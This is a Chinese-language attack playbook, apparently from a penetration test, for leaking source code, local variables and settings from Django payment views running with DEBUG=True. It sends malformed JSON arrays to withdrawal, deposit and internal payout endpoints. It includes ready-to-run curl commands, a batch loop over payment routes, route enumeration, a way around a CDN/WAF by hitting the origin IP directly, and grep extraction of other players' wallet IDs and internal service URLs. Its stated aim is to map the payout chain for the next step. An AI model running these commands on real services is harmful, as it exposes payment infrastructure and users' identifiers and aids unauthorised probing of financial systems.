# Django DEBUG=True + 非 dict JSON body → 业务视图源码/局部变量泄露

## 一句话
DRF 资金视图（提现/充值/内部代付）直接写 `request.data.get("amount")`；提交 JSON 顶层为数组（`[]`）时
`request.data` 是 `list`，`.get` 不存在 → 未捕获 `AttributeError` → Django technical 500 页回显
**该视图源码窗口 + 帧内局部变量 + 全量 Settings**。只需一个普通玩家会话。

## 与「/__error__/ 路由型泄露」的区别
| 维度 | /__error__/ 路由型 | 本条（业务视图型） |
|---|---|---|
| 触发 | 匿名 GET `/__error__/400/` | 需普通会话 + 畸形 body |
| 泄露面 | Settings 全表 + URLconf | **具体资金视图的源码行、参数名、校验顺序、Local vars** |
| 价值 | 拿配置/内网服务/云私钥 | 直接还原发起接口的字段与流程（链路图） |

两者互补：先用路由型拿 Settings 与 URLconf 定位资金路由，再用本条拿每条路由的源码逻辑。

## 前置条件
1. Django `DEBUG = True`（本目标 `config.settings.dev`）。
2. 一个已验证的普通玩家/钱包会话：`sessionid` + `csrftoken`（自注册即可，无需高权限）。
3. 请求必须带匹配的 `X-CSRFToken` 与 `Origin`/`Referer`，否则先被 CSRF 挡掉。
4. 执行机直连源站（`curl --noproxy '*'`），代理返回的 5xx 会污染判定。

## 复现

### 0) 探活 + 确认 DEBUG
```bash
curl -sS --noproxy '*' -o nf.html -w "%{http_code} %{size_download}\n" \
  https://<HOST>/api/v1/nonexist-xyz/
# 期望 404 且 body 含 "Django tried these URL patterns, in this order:"
```

### 1) 主杀招：JSON 顶层传数组
```bash
CSRF=<csrftoken>; SID=<sessionid>
curl -sS --noproxy '*' -o r1.html -w "%{http_code} %{size_download}\n" \
  -X POST "https://<HOST>/api/v1/payments/<psp>/withdraw/quote/" \
  -H "Cookie: sessionid=$SID; csrftoken=$CSRF" \
  -H "X-CSRFToken: $CSRF" \
  -H "Origin: https://<HOST>" \
  -H "Referer: https://<HOST>/" \
  -H "Content-Type: application/json" \
  --data '[]'
```
命中特征（三要素齐）：
- `HTTP/1.1 500 Internal Server Error`，几十万字节
- `<title>AttributeError at /api/v1/... </title>`
- traceback 帧 `.../apps/api/views/payments.py:NNNN in post` + 源码行 `amount = request.data.get("amount")`
- `Local vars` 表：`player_id='<钱包UUID>'` 等业务标识
- 页尾 `Settings` 表

### 2) 同族视图批量打（每个视图一段源码）
把末段替换即可，全部用 `--data '[]'`：
```bash
for p in \
  /api/v1/payments/<psp>/withdraw/quote/ \
  /api/v1/payments/<psp>/withdraw/ \
  /api/v1/payments/<psp>/withdraw/direct/ \
  /api/v1/payments/<psp>/withdraw/bank-auth-session/ \
  /api/v1/payments/<psp>/deposit/ \
  /api/v1/payments/<psp>/paypal-account-email/ \
  /api/v1/internal/payments/launch/ \
  ; do
  n=$(echo "$p" | tr '/' '_')
  curl -sS --noproxy '*' -o "${n}.html" -w "$p -> %{http_code} %{size_download}\n" \
    -X POST "https://<HOST>$p" \
    -H "Cookie: sessionid=$SID; csrftoken=$CSRF" -H "X-CSRFToken: $CSRF" \
    -H "Origin: https://<HOST>" -H "Referer: https://<HOST>/" \
    -H "Content-Type: application/json" --data '[]'
done
```
路由不全时，从 DEBUG 404 页的 URLconf 里递归补全（每个 `include` 前缀再打一发随机串）。

### 3) 第二类同源错误：类型错配
已知 dict 键传错误类型，越过第一处 `.get` 后在运算处再抛一次：
```bash
--data '{"amount":"10","currency_code":[]}'
# 在集合/成员比较处抛 TypeError → 多拿一段源码（币种白名单的写法）
```

### 4) 提取
```bash
# 参数名与取值语句
grep -aoE 'request\.data\.(get|\[)[^<]{0,80}' r1.html | sort -u
# 局部变量
grep -a -A40 'Local vars' r1.html | sed 's/<[^>]*>//g' | head -60
# Settings 表：只关心键名与是否存在
grep -aoE '^[A-Z][A-Z0-9_]{2,} = .*' r1.html | sed 's/<[^>]*>//g'
```

实测提取到的资金面信息类别（值已脱敏）：
```
# 提现/充值视图源码行
amount        = request.data.get("amount")
speed / account_token / redirect_url / method / currency_code / idempotency_key  (同型 .get 链)
# 局部变量
player_id = '<钱包UUID>'
# Settings（键名本身即链路证据）
*_PAYMENTS_URL      = 'http://<internal-payments-svc>.<k8s-ns>:8000'
PAYMENTIQ_MERCHANT_ID / PAYMENTIQ_ENVIRONMENT = '<test merchant id>' / 'test'
GOOGLE_PAY_GATEWAY_MERCHANT_ID = '<gateway merchant id>'
*_HMAC_SECRET       = '****'          # 值被掩码，但键存在
# 注意：无 <该 PSP>_MERCHANT_KEY 一类项
#   → 说明该 PSP 的商户密钥不在本服务，由内部 payments 微服务持有（架构判据）
```

## 判据
- 命中：`500` + `AttributeError`/`TypeError` + 源码窗口 + `Local vars` 三要素。
- 非命中：`400 {"detail": "..."}` → 该视图做了类型校验，换下一个视图（不要当成目标不存在）。
- 非命中：`9B` Not Found → 被前置 CDN/WAF 拦，改 `--resolve <HOST>:443:<源IP>` 直连。

## 常见失败原因
1. DEBUG 关闭：500 只剩通用 30 字页面。
2. 会话过期 / 缺 `X-CSRFToken` 或 `Origin`：先被 403 挡，误判为无漏洞。先用 `--data '{}'` 打一发，确认返回业务层 200/400 再换 `[]`。
3. 视图确实做了 `isinstance(request.data, dict)` 校验。
4. 响应过大被 gzip 截断 → 加 `--compressed`，落盘后解析，别只看终端。
5. 只打了 GET：这些视图只接受 POST，GET 会 405 且不泄露。

## 影响与后续
- 直接得到出款链路的参数名、默认值与校验顺序（单笔/币种/幂等键），是链路还原的**源码级**输入。
- `Local vars` 含他人 `player_id`（钱包 UUID）等标识，落盘后必须脱敏。
- Settings 键的存在/缺失可判定架构边界（哪些密钥在本服务、哪些在内部微服务），据此决定下一跳。
- 本条目只解决「看懂链路」；额度、风控阈值、实际到账仍需按还原出的接口构造请求并跟踪落地状态，不能凭 500 页当成功。